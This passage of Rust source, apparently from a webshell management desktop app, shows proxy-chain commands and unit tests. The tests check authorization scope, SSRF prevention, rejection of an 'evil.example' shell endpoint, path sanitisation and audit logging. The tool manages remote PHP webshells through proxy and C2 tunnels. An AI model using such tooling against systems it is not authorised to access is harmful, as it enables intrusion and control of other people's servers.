                caller,
                serde_json::json!({
                    "hops": spec.hops.iter().map(|hop| serde_json::json!({
                        "host": hop.host,
                        "port": hop.port,
                    })).collect::<Vec<_>>(),
                    "target_host": spec.target_host,
                    "target_port": spec.target_port,
                    "local_port": spec.local_port,
                }),
            )
            .target(target_host),
            || {
                let chain = crate::proxy_chain::start_local_listener(
                    hops,
                    fixed,
                    spec.local_port,
                    timeout,
                )?;
                let chain_id = uuid::Uuid::new_v4().to_string();
                let local_addr = chain.addr();
                state
                    .proxy_chains
                    .lock()
                    .map_err(|_| "代理链注册表锁异常".to_string())?
                    .insert(chain_id.clone(), chain);

                if let Ok(database) = state.database.lock() {
                    let _ = database.record_audit(
                        None,
                        None,
                        "proxy.chain.start",
                        "success",
                        &format!("链路：{chain_id}；{local_addr}；{} 跳", spec.hops.len()),
                    );
                }
                Ok(serde_json::json!({
                    "chainId": chain_id,
                    "localAddr": local_addr,
                    "hops": spec.hops.len(),
                }))
            },
        )
    })
    .await
}

#[tauri::command]
pub async fn proxy_chain_stop(chain_id: String, app: AppHandle) -> Result<(), String> {
    blocking(app, move |state| {
        let chain = state
            .proxy_chains
            .lock()
            .map_err(|_| "代理链注册表锁异常".to_string())?
            .remove(&chain_id)
            .ok_or_else(|| format!("代理链不存在：{chain_id}"))?;
        chain.stop();
        if let Ok(database) = state.database.lock() {
            let _ = database.record_audit(
                None,
                None,
                "proxy.chain.stop",
                "success",
                &format!("链路：{chain_id}"),
            );
        }
        Ok(())
    })
    .await
}

#[tauri::command]
pub async fn proxy_chain_list(app: AppHandle) -> Result<Vec<serde_json::Value>, String> {
    blocking(app, move |state| {
        let chains = state
            .proxy_chains
            .lock()
            .map_err(|_| "代理链注册表锁异常".to_string())?;
        Ok(chains
            .iter()
            .map(|(id, chain)| serde_json::json!({ "chainId": id, "localAddr": chain.addr() }))
            .collect())
    })
    .await
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::protocol::{MOCK_PROTOCOL_ID, ProtocolRegistry};
    use crate::session::SessionManager;
    use crate::storage::Database;
    use dosword_sdk::domain::{CreateShell, CreateWorkspace};
    use std::sync::Mutex;

    fn app_state() -> AppState {
        AppState {
            database: Mutex::new(Database::open(":memory:").unwrap()),
            sessions: Mutex::new(SessionManager::new()),
            protocols: ProtocolRegistry::builtin(),
            feature_plugins: std::sync::Mutex::new(dosword_sdk::FeaturePluginRegistry::builtin()),
            ptys: crate::pty::PtyRegistry::new(),
            dir_cache: Mutex::new(crate::DirCache::new()),
            proxy_chains: Mutex::new(std::collections::HashMap::new()),
            upload_checkpoints: Mutex::new(std::collections::HashMap::new()),
            download_checkpoints: Mutex::new(std::collections::HashMap::new()),
            settings_override: Mutex::new(None),
            policy: crate::policy::PolicyEngine::new(),
            jobs: crate::ops::jobs::JobRegistry::new(),
            tunnels: Mutex::new(std::collections::HashMap::new()),
            tunnel_socks: Mutex::new(std::collections::HashMap::new()),
            tunnel_c2: Mutex::new(std::collections::HashMap::new()),
        }
    }

    fn add_workspace(db: &mut Database, scope: &str, expires_at: Option<String>) -> String {
        db.create_workspace(CreateWorkspace {
            name: "Lab".into(),
            authorization_scope: scope.into(),
            expires_at,
        })
        .unwrap()
        .id
    }

    fn add_shell(state: &AppState, workspace_id: &str, protocol_id: &str) -> ShellProfile {
        state
            .database
            .lock()
            .unwrap()
            .create_shell(
                CreateShell {
                    workspace_id: workspace_id.into(),
                    name: "t".into(),
                    endpoint: "mock://local".into(),
                    runtime: "php".into(),
                    protocol_id: protocol_id.into(),
                    password: Some("secret".into()),
                    protocol_params: None,
                    confirm_network: false,
                    tags: None,
                },
                protocol_id,
            )
            .unwrap()
    }

    #[test]
    fn encode_text_gbk_round_trip() {
        // "中文" 的 GBK 编码（浏览器 TextEncoder 不支持，走后端）
        let encoded = encode_text_impl("中文测试", "gbk").unwrap();
        let bytes = base64::engine::general_purpose::STANDARD
            .decode(&encoded)
            .unwrap();
        assert_eq!(bytes, b"\xd6\xd0\xce\xc4\xb2\xe2\xca\xd4", "GBK 字节应正确");
        // 用 encoding_rs 解码验证往返
        let (decoded, _, _) = encoding_rs::GBK.decode(&bytes);
        assert_eq!(decoded, "中文测试");
        // 不支持编码
        assert!(encode_text_impl("x", "utf-16").is_err());
    }

    #[test]
    fn test_connection_mock_protocol_ok() {
        let state = app_state();
        let result = test_connection_impl(
            &state,
            "mock://local",
            "secret",
            MOCK_PROTOCOL_ID,
            None,
            None,
            false,
        );
        assert!(result.is_ok(), "mock 协议探测应成功：{result:?}");
        assert_eq!(result.unwrap().status, "online");
    }

    #[test]
    fn test_connection_unknown_protocol_rejected() {
        let state = app_state();
        let result = test_connection_impl(
            &state,
            "mock://local",
            "secret",
            "unknown.v1",
            None,
            None,
            false,
        );
        assert!(result.is_err(), "未知协议应报错");
        assert!(result.unwrap_err().contains("未知协议"));
    }

    #[test]
    fn test_connection_invalid_endpoint_rejected() {
        let state = app_state();
        let result = test_connection_impl(
            &state,
            "not-a-url",
            "secret",
            MOCK_PROTOCOL_ID,
            None,
            None,
            false,
        );
        assert!(result.is_err(), "非法 URL 应报错");
    }

    /// 回归：登记前的连通性测试此前只检查全局开关，可探测任意主机（SSRF）。
    ///
    /// 用 TEST-NET-1（192.0.2.1，RFC 5737 黑洞地址）避免依赖真实外网；
    /// 超时压到 1 秒，保证用例快速失败。
    #[test]
    fn test_connection_requires_scope_unless_overridden() {
        let enable_network = |state: &AppState| {
            state
                .database
                .lock()
                .unwrap()
                .update_settings(&AppSettings {
                    http_enabled: true,
                    default_timeout_secs: 1,
                    ..AppSettings::default()
                })
                .unwrap();
        };

        // 开启真实网络但没有 Workspace → 必须被范围校验拒绝
        let state = app_state();
        enable_network(&state);
        let denied = test_connection_impl(
            &state,
            "http://192.0.2.1/shell.php",
            "secret",
            "builtin.php.v1",
            None,
            None,
            false,
        );
        let message = denied.unwrap_err();
        assert!(
            message.contains("不在任何 Workspace"),
            "越界目标应被范围校验拒绝：{message}"
        );

        // 显式覆盖 → 通过范围校验，仅因目标不可达而失败（错误不应再是范围拒绝）
        let state2 = app_state();
        enable_network(&state2);
        let overridden = test_connection_impl(
            &state2,
            "http://192.0.2.1/shell.php",
            "secret",
            "builtin.php.v1",
            None,
            None,
            true,
        );
        let err = overridden.expect_err("不可达目标应连接失败");
        assert!(
            !err.contains("不在任何 Workspace"),
            "显式覆盖后不应再被范围拒绝：{err}"
        );
    }

    #[test]
    fn backup_shells_writes_timestamped_file() {
        let state = app_state();
        let wid = add_workspace(&mut state.database.lock().unwrap(), "scope-a", None);
        add_shell(&state, &wid, MOCK_PROTOCOL_ID);
        let dir = std::env::temp_dir().join("dosword-backup-test");
        let _ = std::fs::remove_dir_all(&dir);
        let file = backup_shells_impl(&state, &dir.to_string_lossy()).unwrap();
        assert!(std::path::Path::new(&file).exists(), "备份文件应存在");
        let content = std::fs::read_to_string(&file).unwrap();
        assert!(content.contains("mock://local"), "备份应包含 Shell 配置");
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn export_shells_returns_json_array() {
        let state = app_state();
        let wid = add_workspace(&mut state.database.lock().unwrap(), "scope-a", None);
        add_shell(&state, &wid, MOCK_PROTOCOL_ID);
        let json = export_shells_impl(&state).unwrap();
        let items: Vec<serde_json::Value> = serde_json::from_str(&json).unwrap();
        assert_eq!(items.len(), 1);
        assert!(items[0]["endpoint"].as_str().is_some());
    }

    /// 同一批里重复出现的 endpoint 只导入第一个（此前只与库内已有端点比对）。
    #[test]
    fn import_shells_dedupes_within_batch() {
        let state = app_state();
        let wid = add_workspace(&mut state.database.lock().unwrap(), "scope-a", None);
        let item = |name: &str| {
            serde_json::json!({
                "name": name,
                "endpoint": "mock://same",
                "runtime": "php",
                "protocol_id": MOCK_PROTOCOL_ID,
                "password": "x",
                "protocol_params": "{}",
                "tags": []
            })
        };
        let payload = serde_json::json!([item("first"), item("second")]).to_string();
        let result = import_shells_impl(&state, &payload, &wid).expect("导入应成功");
        assert_eq!(result.imported, 1, "批内重复只导入一个");
        assert_eq!(result.skipped, 1);
        let (total, shells) = state
            .database
            .lock()
            .unwrap()
            .query_shells(&dosword_sdk::domain::ShellQuery::default())
            .unwrap();
        assert_eq!(total, 1);
        assert_eq!(shells[0].name, "first", "保留先出现的那个");
    }

    #[test]
    fn import_shells_dedupes_endpoint() {
        let state = app_state();
        let wid = add_workspace(&mut state.database.lock().unwrap(), "scope-a", None);
        add_shell(&state, &wid, MOCK_PROTOCOL_ID);
        let payload = serde_json::json!([
            {
                "name": "dup",
                "endpoint": "mock://local",
                "runtime": "php",
                "protocol_id": MOCK_PROTOCOL_ID,
                "password": "x",
                "protocol_params": "{}",
                "tags": []
            },
            {
                "name": "new",
                "endpoint": "mock://remote",
                "runtime": "php",
                "protocol_id": MOCK_PROTOCOL_ID,
                "password": "y",
                "protocol_params": "{}",
                "tags": ["t"]
            },
            {
                "name": "bad",
                "endpoint": "mock://bad",
                "runtime": "php",
                "protocol_id": "unknown.v1",
                "password": "z",
                "protocol_params": "{}",
                "tags": []
            }
        ]);
        let result = import_shells_impl(&state, &payload.to_string(), &wid).unwrap();
        assert_eq!(result.imported, 1, "仅有效且不重复的应导入");
        assert_eq!(result.skipped, 2, "重复 endpoint 与未知协议应跳过");
    }

    #[test]
    fn import_shells_enforces_workspace_scope() {
        let state = app_state();
        let wid = add_workspace(&mut state.database.lock().unwrap(), "localhost", None);
        let payload = serde_json::json!([
            {
                "name": "in-scope",
                "endpoint": "http://localhost/shell.php",
                "runtime": "php",
                "protocol_id": "builtin.php.v1",
                "password": "x",
                "protocol_params": "{}",
                "tags": []
            },
            {
                "name": "out-of-scope",
                "endpoint": "http://evil.example/shell.php",
                "runtime": "php",
                "protocol_id": "builtin.php.v1",
                "password": "y",
                "protocol_params": "{}",
                "tags": []
            }
        ]);
        let result = import_shells_impl(&state, &payload.to_string(), &wid).unwrap();
        assert_eq!(result.imported, 1, "仅授权范围内的应导入");
        assert_eq!(result.skipped, 1, "越界 endpoint 应被跳过");
        let shells = state.database.lock().unwrap().list_shells().unwrap();
        assert!(shells.iter().all(|s| !s.endpoint.contains("evil.example")));
    }

    #[test]
    fn batch_update_shells_sets_tags() {
        let state = app_state();
        let wid = add_workspace(&mut state.database.lock().unwrap(), "scope-a", None);
        let shell = add_shell(&state, &wid, MOCK_PROTOCOL_ID);
        let count = batch_update_shells_impl(
            &state,
            std::slice::from_ref(&shell.id),
            Some(vec!["prod".to_string()]),
            None,
        )
        .unwrap();
        assert_eq!(count, 1);
        let updated = state
            .database
            .lock()
            .unwrap()
            .shell(&shell.id)
            .unwrap()
            .unwrap();
        assert_eq!(updated.tags, vec!["prod"]);
    }

    fn register_session(state: &AppState, shell: &ShellProfile) -> String {
        let protocol = state.protocols.get(&shell.protocol_id).unwrap();
        let settings = state.database.lock().unwrap().get_settings().unwrap();
        let (session, probe) = protocol.connect(shell, &settings).unwrap();
        state.sessions.lock().unwrap().insert(
            &shell.id,
            &shell.workspace_id,
            &shell.protocol_id,
            Arc::from(session),
            probe,
        )
    }

    /// 插件禁用门禁：禁用后拒绝执行；未禁用 / 空名单放行；只禁一个不影响其他。
    #[test]
    fn disabled_plugin_is_rejected() {
        let mut settings = AppSettings::default();
        assert!(ensure_plugin_enabled(&settings, "sysinfo").is_ok());
        settings.disabled_plugins = vec!["sysinfo".into()];
        let error = ensure_plugin_enabled(&settings, "sysinfo").unwrap_err();
        assert!(error.contains("已在设置中禁用"), "{error}");
        assert!(ensure_plugin_enabled(&settings, "zip").is_ok());
    }

    /// 旧版设置的 JSON 没有 `disabledPlugins` 字段：必须能反序列化（默认空）。
    #[test]
    fn legacy_settings_json_defaults_disabled_plugins() {
        let settings = AppSettings::default();
        let mut value = serde_json::to_value(&settings).unwrap();
        value.as_object_mut().unwrap().remove("disabledPlugins");
        let parsed: AppSettings = serde_json::from_value(value).unwrap();
        assert!(parsed.disabled_plugins.is_empty());
    }

    /// P5：连接时把 Workspace 授权过期时间快照进会话（此后复查免查库）。
    /// 该读取在**会话锁之外** —— 锁序约定见 `AppState` 文档。
    #[test]
    fn connect_shell_snapshots_workspace_expiry() {
        let state = app_state();
        let expires = "2030-01-01T00:00:00+08:00".to_string();
        let workspace_id = add_workspace(
            &mut state.database.lock().unwrap(),
            "localhost",
            Some(expires.clone()),
        );
        let shell = add_shell(&state, &workspace_id, MOCK_PROTOCOL_ID);
        let (_result, session_id) = connect_shell_impl(&state, &shell.id).expect("连接应成功");
        let snapshot = state
            .sessions
            .lock()
            .unwrap()
            .get_mut(&session_id)
            .expect("会话应存在")
            .workspace_expires_at
            .clone();
        assert_eq!(snapshot, Some(expires), "连接时应快照授权过期时间");
    }

    /// 断开会话：会话被移除 + 写 `shell.disconnect` 审计。
    /// 审计在**会话锁之外**执行（此前临时守卫会活到 if-let 结束，把一次写库+fsync
    /// 全程压在全局会话锁上）。
    #[test]
    fn disconnect_shell_removes_session_and_audits() {
        let state = app_state();
        let workspace_id = add_workspace(&mut state.database.lock().unwrap(), "localhost", None);
        let shell = add_shell(&state, &workspace_id, MOCK_PROTOCOL_ID);
        let session_id = register_session(&state, &shell);

        disconnect_shell_impl(&state, &session_id).expect("断开应成功");
        assert!(
            state.sessions.lock().unwrap().get_mut(&session_id).is_err(),
            "会话应已被移除"
        );
        let (_, events) = state
            .database
            .lock()
            .unwrap()
            .query_audit(&AuditFilter {
                workspace_id: None,
                shell_id: Some(shell.id.clone()),
                action: None,
                outcome: None,
                limit: None,
                offset: None,
            })
            .expect("审计查询应成功");
        assert!(
            events
                .iter()
                .any(|event| event.action == "shell.disconnect"),
            "应写入 shell.disconnect 审计：{events:?}"
        );
    }

    /// W6 CLI：运行期设置覆盖只影响 effective_settings，不写回数据库。
    #[test]
    fn settings_override_replaces_effective_settings_only() {
        let state = app_state();
        let base = state.database.lock().unwrap().get_settings().unwrap();
        assert_eq!(
            state.effective_settings(base.clone()).default_timeout_secs,
            base.default_timeout_secs
        );
        let mut overridden = base.clone();
        overridden.default_timeout_secs = 7;
        overridden.tls_verify = true;
        state.set_settings_override(overridden);
        let effective = state.effective_settings(base.clone());
        assert_eq!(effective.default_timeout_secs, 7);
        assert!(effective.tls_verify);
        // 数据库里的设置保持不变
        assert_eq!(
            state
                .database
                .lock()
                .unwrap()
                .get_settings()
                .unwrap()
                .default_timeout_secs,
            base.default_timeout_secs
        );
    }

    /// W4 续传：远端路径拆分（POSIX + Windows 分隔符）。
    #[test]
    fn split_parent_handles_posix_and_windows_paths() {
        assert_eq!(split_parent("/var/www/a.txt"), Some(("/var/www", "a.txt")));
        assert_eq!(split_parent("/a.txt"), Some(("/", "a.txt")));
        assert_eq!(split_parent("C:\\www\\a.txt"), Some(("C:\\www", "a.txt")));
        assert_eq!(split_parent("a.txt"), None);
        assert_eq!(split_parent("/var/www/"), None);
    }

    #[test]
    fn with_session_runs_outside_lock() {
        let state = app_state();
        let workspace_id = add_workspace(&mut state.database.lock().unwrap(), "localhost", None);
        let shell = add_shell(&state, &workspace_id, MOCK_PROTOCOL_ID);
        let session_id = register_session(&state, &shell);

        // f 在会话锁释放后执行（锁内仅取出 Arc 克隆）
        let result = with_session(&state, &session_id, |_session| Ok(42u8));
        assert_eq!(result.unwrap(), 42);
    }

    #[test]
    fn with_session_missing_is_rejected() {
        let state = app_state();
        let result = with_session(&state, "s0", |_| Ok(()));
        assert!(result.is_err(), "不存在的会话应报错");
        assert!(result.unwrap_err().contains("会话不存在"));
    }

    #[test]
    fn session_ctx_resolves_shell_and_settings() {
        let state = app_state();
        let workspace_id = add_workspace(&mut state.database.lock().unwrap(), "localhost", None);
        let shell = add_shell(&state, &workspace_id, MOCK_PROTOCOL_ID);
        let session_id = register_session(&state, &shell);

        let ctx = session_ctx(&state, &session_id).expect("上下文解析应成功");
        assert_eq!(ctx.shell.id, shell.id);
        assert_eq!(ctx.workspace_id, workspace_id);
        assert_eq!(ctx.protocol.id(), MOCK_PROTOCOL_ID);
    }

    #[test]
    fn session_ctx_rejects_expired_workspace() {
        let state = app_state();
        let workspace_id = add_workspace(
            &mut state.database.lock().unwrap(),
            "localhost",
            Some("2000-01-01T00:00:00+08:00".into()),
        );
        let shell = add_shell(&state, &workspace_id, MOCK_PROTOCOL_ID);
        let session_id = register_session(&state, &shell);

        match session_ctx(&state, &session_id) {
            Err(message) => assert!(message.contains("过期"), "应提示过期：{message}"),
            Ok(_) => panic!("过期 Workspace 应禁止会话操作"),
        }
    }

    #[test]
    fn require_authorized_for_gates_real_network() {
        let state = app_state();
        let workspace_id = add_workspace(&mut state.database.lock().unwrap(), "localhost", None);
        let shell = add_shell(&state, &workspace_id, "builtin.php.v1");
        let settings = AppSettings {
            http_enabled: false,
            ..AppSettings::default()
        };

        // 网络协议 + 全局开关关闭 → 拒绝
        let result = require_authorized_for(&state, &shell, &settings);
        assert!(result.is_err());
        assert!(result.unwrap_err().contains("真实网络协议未启用"));

        // Mock 协议 → 直接放行
        let shell_mock = add_shell(&state, &workspace_id, MOCK_PROTOCOL_ID);
        let result = require_authorized_for(&state, &shell_mock, &settings);
        assert!(result.is_ok());
    }

    #[test]
    fn require_authorized_for_checks_scope() {
        let state = app_state();
        let workspace_id =
            add_workspace(&mut state.database.lock().unwrap(), "other.example", None);
        let shell = add_shell(&state, &workspace_id, "builtin.php.v1");
        // PHP 协议 shell 端点不在授权范围内，即使开关开启也会被拒绝
        let settings = AppSettings {
            http_enabled: true,
            ..AppSettings::default()
        };
        let result = require_authorized_for(&state, &shell, &settings);
        assert!(result.is_err(), "越界端点应被拒绝");
        assert!(result.unwrap_err().contains("授权范围"));
    }

    #[test]
    fn load_shell_and_settings_missing_shell() {
        let state = app_state();
        let result = load_shell_and_settings(&state, "nope");
        assert!(result.is_err());
        assert!(result.unwrap_err().contains("不存在"));
    }

    /// 回归：本地路径策略（此前只拒 POSIX 前缀，Windows 上等于没有校验）。
    #[test]
    fn sanitize_local_path_enforces_policy() {
        let state = app_state();

        // 相对路径一律拒绝
        assert!(sanitize_local_path(&state, "relative.txt", false).is_err());
        // UNC / 设备路径拒绝
        assert!(sanitize_local_path(&state, r"\\server\share\a.txt", false).is_err());
        assert!(sanitize_local_path(&state, r"\\?\C:\Windows\win.ini", false).is_err());
        // 备用数据流（ADS）拒绝
        let ads = std::env::temp_dir().join("dosword-ads:secret");
        let err = sanitize_local_path(&state, &ads.to_string_lossy(), true).unwrap_err();
        assert!(err.contains("ADS"), "{err}");

        // 系统临时目录属于默认允许根
        let writable = std::env::temp_dir().join("dosword-policy-write.txt");
        assert!(
            sanitize_local_path(&state, &writable.to_string_lossy(), true).is_ok(),
            "临时目录应在默认允许范围内"
        );

        // 读取必须是已存在的普通文件
        let missing = std::env::temp_dir().join("dosword-policy-missing.txt");
        let _ = std::fs::remove_file(&missing);
        assert!(sanitize_local_path(&state, &missing.to_string_lossy(), false).is_err());
        std::fs::write(&missing, b"x").unwrap();
        assert!(sanitize_local_path(&state, &missing.to_string_lossy(), false).is_ok());
        let _ = std::fs::remove_file(&missing);

        // 目录不能当作文件读取
        let dir = std::env::temp_dir();
        assert!(sanitize_local_path(&state, &dir.to_string_lossy(), false).is_err());

        // 系统目录始终拒绝（写入路径按父目录判定）
        #[cfg(windows)]
        if let Ok(root) = std::env::var("SystemRoot") {
            let target = std::path::Path::new(&root).join("dosword-should-not-write.txt");
            let err = sanitize_local_path(&state, &target.to_string_lossy(), true).unwrap_err();
            assert!(err.contains("系统目录"), "{err}");
        }
        #[cfg(not(windows))]
        assert!(sanitize_local_path(&state, "/etc/dosword-test", true).is_err());
    }

    /// 回归：插件参数摘要曾用 `&s[..64]`（字节切片）截断，中文等多字节字符
    /// 落在第 64 字节中间会 panic；release `panic="abort"` 会终止整个进程。
    #[test]
    fn truncate_chars_never_splits_multibyte() {
        // 62 个 ASCII + 中文：第 64 字节落在「中」的中间（旧实现此处 panic）
        let value = format!("{}中文测试", "a".repeat(62));
        let out = truncate_chars(&value, 64);
        assert!(out.ends_with('…'), "超长应截断：{out}");
        assert_eq!(out.chars().count(), 65, "64 字符 + 省略号");

        // 纯中文（每字符 3 字节）
        let chinese = "中".repeat(100);
        assert_eq!(truncate_chars(&chinese, 64).chars().count(), 65);

        // 恰好 64 字符不截断、无省略号
        let exact = "b".repeat(64);
        assert_eq!(truncate_chars(&exact, 64), exact);

        // 空串与多字节边界
        assert_eq!(truncate_chars("", 64), "");
        assert_eq!(truncate_chars("中文", 64), "中文");
    }

    /// 回归：上传分块曾用 `&content_b64[a..b]`（字节切片），非 ASCII 输入 panic。
    #[test]
    fn base64_slice_rejects_non_ascii_instead_of_panicking() {
        // 合法 ASCII 分块照常返回
        assert_eq!(base64_slice("QUJDRA==", 0, 4).unwrap(), "QUJD");
        assert_eq!(base64_slice("QUJDRA==", 4, 8).unwrap(), "RA==");
        // 多字节字符边界 → 显式错误而非 panic
        let cjk = "中文中文";
        assert!(base64_slice(cjk, 0, 2).is_err(), "非字符边界必须报错");
        assert!(base64_slice(cjk, 1, 3).is_err());
        // 越界同样报错
        assert!(base64_slice("QUJD", 0, 99).is_err());
        // 整串区间（0..len）永远是合法字符边界，不应报错
        assert_eq!(base64_slice(cjk, 0, cjk.len()).unwrap(), cjk);
    }
}
